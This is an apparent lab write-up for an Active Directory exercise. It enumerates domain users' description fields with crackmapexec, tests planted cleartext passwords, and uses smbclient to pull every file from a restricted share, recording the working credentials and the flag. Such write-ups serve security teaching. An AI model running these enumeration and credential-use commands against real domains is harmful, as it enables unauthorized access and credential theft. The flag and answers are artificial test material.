# Task 2. LDAP Enumeration and BloodHound

**Description**:



Active Directory user attributes such as description are readable by any authenticated domain user including remotely over SMB. Administrators sometimes store passwords or sensitive notes in these fields for convenience, unknowingly exposing credentials to any attacker with a foothold in the domain.



**Your mission**:

- Enumerate all domain users and their description fields
- Identify a cleartext password stored in one of the descriptions
- Use those credentials to authenticate and access a restricted SMB share

**Tools**: `crackmapexec`, `smbclient`



**Hint**:



Read every description carefully during your enumeration. The password is hiding in plain sight.



**Flag location**:



Inside a restricted SMB share accessible only with the discovered credentials.

**Repo:**

- GitHub repository: `dlh-cyber_security`
- Directory: `Active_directory/0x02-AD_Enumeration_attack`
- File: `2-flag.txt`


## **Solution**:


**Goal:** enumerate every user's `description` field, spot a cleartext
password hidden among them, and use it to reach a restricted share.

**1. Dump every domain user with their description, using `crackmapexec`'s
built-in enumeration:**

```bash
crackmapexec smb 192.168.56.20 -u legacy -p 'Password123' --users
```

- `--users` — enumerates domain users over SMB (via SAMR), including each
  account's `description` field inline — much faster to scan than raw
  LDIF output

Two accounts had literal passwords written in their descriptions:

- `dreeves` → `Temp password: Reeves@Temp2024`
- `svc_app` → `Application Service - Password: AppServ1ce!`

**2. Verify each candidate rather than trust it blindly** (this lab plants
decoy credentials that read exactly like real ones):

```bash
crackmapexec smb 192.168.56.20 -u dreeves -p 'Reeves@Temp2024'
```

Result: `STATUS_LOGON_FAILURE` — confirmed decoy.

```bash
crackmapexec smb 192.168.56.20 -u svc_app -p 'AppServ1ce!'
```

Result: valid login. Also double-checked for any password hidden in a
**base64-encoded** description (LDIF encodes non-ASCII or special
characters this way, which would hide a credential from a plain-text
search):

```bash
ldapsearch -x -H ldap://192.168.56.20 -D "legacy@pentestlab.local" -w 'Password123' -b "DC=PENTESTLAB,DC=local" -s sub "(objectClass=user)" cn description -o ldif-wrap=no > /tmp/all_descriptions.txt
grep "^description::" /tmp/all_descriptions.txt | while IFS='::' read -r _ val; do echo "$val" | base64 -d; done
```

Nothing further turned up — `svc_app` was the only genuinely working
credential.

**3. Check every visible share with `svc_app` for actual (not just
listed) access:**

```bash
smbclient //192.168.56.20/IT -U 'svc_app%AppServ1ce!' -c 'ls'
```

The `IT` share (and its duplicate, `IT-Share`) contained
`flag_t2.txt`, plus three other interesting files pulled at the same
time for later use:

```bash
smbclient //192.168.56.20/IT -U 'svc_app%AppServ1ce!' -c 'prompt off; mget *'
```

- `prompt off` — disables the per-file confirmation prompt
- `mget *` — downloads every file in the current remote directory

**Flag:** `FLAG_M2_T2{876f7f1cc534f1a69c66cfc89d66371ca83f8d30ad6487a2829d2058db71}`

The other files downloaded from `IT` (`passwords.txt`,
`db_connections.txt`, `vpn_config.txt`) contained a mix of one genuine
credential (`jadmin:Welcome2024!`, confirmed as local admin via
`crackmapexec`) and several decoys (fake `Administrator`, `svc_backup`,
`svc_sql`, and `legacy` passwords that all failed authentication) — used
directly in Task 3.

---
